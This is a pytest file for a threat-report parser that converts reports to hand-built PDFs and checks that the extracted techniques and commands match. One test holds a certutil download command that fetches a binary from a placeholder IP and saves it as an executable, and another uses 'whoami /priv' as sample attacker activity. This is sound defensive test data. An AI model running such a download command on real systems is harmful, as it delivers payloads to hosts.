"""Tests for PDF threat reports (reports/pdf_text.py) through the extractor and the pipeline."""
import json
import os
import sys

import pytest

REPO = os.path.abspath(os.path.join(os.path.dirname(__file__), ".."))
sys.path.insert(0, REPO)

from reports.pdf_text import pdf_to_text, looks_like_pdf  # noqa: E402
from reports.report_parser import extract_all, to_text  # noqa: E402
from pipeline.run_report import read_report  # noqa: E402

KEY = os.path.join(REPO, "data", "report_answer_key")


def make_pdf(text, lines_per_page=40):
    """A plain PDF (Helvetica, one text line per report line), written by hand for the tests."""
    lines = text.replace("\r", "").split("\n")
    pages = [lines[i:i + lines_per_page] for i in range(0, max(len(lines), 1), lines_per_page)]
    objs = ["<< /Type /Catalog /Pages 2 0 R >>", None, "<< /Type /Font /Subtype /Type1 /BaseFont /Helvetica "
            "/Encoding /WinAnsiEncoding >>"]
    kids = []
    for page in pages:
        body = "BT /F1 9 Tf 11 TL 40 800 Td\n" + "".join(
            "(" + ln.replace("\\", "\\\\").replace("(", "\\(").replace(")", "\\)") + ") Tj T*\n" for ln in page) + "ET"
        raw = body.encode("cp1252", errors="replace")
        objs.append(b"<< /Length %d >>\nstream\n" % len(raw) + raw + b"\nendstream")
        objs.append(f"<< /Type /Page /Parent 2 0 R /MediaBox [0 0 1400 842] /Resources << /Font << /F1 3 0 R >> >> "
                    f"/Contents {len(objs)} 0 R >>")
        kids.append(f"{len(objs)} 0 R")
    objs[1] = f"<< /Type /Pages /Kids [{' '.join(kids)}] /Count {len(kids)} >>"
    out, offsets = bytearray(b"%PDF-1.4\n"), []
    for n, o in enumerate(objs, 1):
        offsets.append(len(out))
        out += f"{n} 0 obj\n".encode() + (o if isinstance(o, bytes) else o.encode()) + b"\nendobj\n"
    xref = len(out)
    out += f"xref\n0 {len(objs) + 1}\n0000000000 65535 f \n".encode()
    out += "".join(f"{o:010d} 00000 n \n" for o in offsets).encode()
    out += f"trailer\n<< /Size {len(objs) + 1} /Root 1 0 R >>\nstartxref\n{xref}\n%%EOF\n".encode()
    return bytes(out)


REPORTS = sorted(json.load(open(os.path.join(KEY, "answers.json"), encoding="utf-8"))["reports"])


@pytest.mark.parametrize("name", REPORTS)
def test_pdf_gives_same_findings_as_text(name):
    raw = open(os.path.join(KEY, name), encoding="utf-8").read()
    text = to_text(raw)  # HTML reports become text first, as a PDF printed from the page would
    pdf = make_pdf(text, lines_per_page=12)
    assert looks_like_pdf(pdf)
    want = {(f["technique"], f["command"]) for f in extract_all(text)}
    got = {(f["technique"], f["command"]) for f in extract_all(pdf_to_text(pdf))}
    assert got == want


def test_backslashes_flags_and_pages_survive():
    line = r"certutil.exe -urlcache -split -f http://203.0.113.7/a.bin C:\Users\Public\a.exe"
    text = pdf_to_text(make_pdf("Intro\n" * 45 + line + "\nend"))
    assert line in text and "\n\n" in text  # second page


def test_read_report_handles_pdf_files(tmp_path):
    p = tmp_path / "r.pdf"
    p.write_bytes(make_pdf("The actor ran whoami /priv to check rights."))
    assert any(f["technique"] == "T1033" for f in extract_all(read_report(str(p))))


def test_not_a_pdf():
    with pytest.raises(ValueError):
        pdf_to_text(b"%PDF-1.4 this is not really a pdf")
